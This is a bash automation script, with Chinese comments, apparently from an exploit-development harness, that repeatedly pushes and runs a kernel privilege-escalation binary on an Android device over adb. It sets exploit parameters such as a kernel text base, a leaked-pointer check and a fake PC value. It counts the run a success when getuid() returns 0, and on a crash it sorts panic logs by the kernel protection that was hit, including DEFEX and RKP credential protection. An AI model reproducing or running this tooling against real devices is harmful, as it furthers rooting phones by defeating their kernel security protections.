#!/bin/bash
# 设备回来后的全自动流程：跑单 MCAST 载体 → 判定 → 崩则抓 KP 判型
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p9}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_X8=1 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_FX4_VERIFY=1 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 ${WAITN:-90}); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 12; done; return 1; }
kp_type(){  # 抓最新 KP 并判型
  local N; N=$(timeout 20 $ADB shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz|head -1' 2>/dev/null|tr -d '\r'|xargs basename 2>/dev/null)
  [ -z "$N" ] && { echo "  [KP] none"; return; }
  timeout 150 $ADB pull "/data/log/$N" tmp/root/kp/ >/dev/null 2>&1
  python3 - "$N" <<'PY'
import sys,zipfile,os,re
n=sys.argv[1]; p=os.path.join("tmp/root/kp",n)
try:
    z=zipfile.ZipFile(p); t=max((z.read(x) for x in z.namelist()),key=len).decode('utf-8','replace')
except Exception as e:
    print("  [KP] open fail",e); raise SystemExit
tags=[]
if "rtmutex_common.h:60" in t: tags.append("top_waiter BUG_ON")
if "rb_insert_color_cached" in t: tags.append("enqueue 慢路径")
if "0000000000000048" in t: tags.append("less(waiter,NULL) 0x48")
if "softdog" in t and "Initiating panic" in t: tags.append("softdog 死锁")
if "defex[1]" in t: tags.append("DEFEX")
if "RKP CRED PROTECTION" in t: tags.append("RKP cred")
for pat in ["Unable to handle kernel paging request at virtual address ([0-9a-f]+)",
            r"PC:([a-z_0-9+]+)", r"Kernel panic - not syncing: ([^\n]{0,60})"]:
    m=re.search(pat,t)
    if m: tags.append(pat.split(":")[0][:22]+" -> "+m.group(1)[:50])
print("  [KP]",n[:46],"|"," ; ".join(tags[:6]) if tags else "unclassified")
PY
}
for a in $(seq 1 ${N:-3}); do
  U0=$(wait_up) || { echo "[$a] device not back"; break; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  M5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')
  echo "[$a] md5=$M5"
  timeout 240 $ADB shell "cd /data/local/tmp && $ENVS timeout 1500 ./glfZ root" 2>&1 | grep -aE "^\[x8\]" | head -1
  U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  M=$(timeout 15 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  G=$(echo "$M"|grep -o "fx4 getuid=[0-9]*"|head -1); R=$(echo "$M"|grep -o "rq1=[-0-9]*"|head -1)
  V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "[$a] $V ${R:-no-rq1} ${G:-no-getuid}"
  echo "    marks: ${M: -110}"
  case "$G" in "fx4 getuid=0") echo "[$a] *** CRITERION B: getuid()==0 ***"; exit 0;; esac
  [ "$V" = "CRASH" ] && kp_type
  sleep 12
done
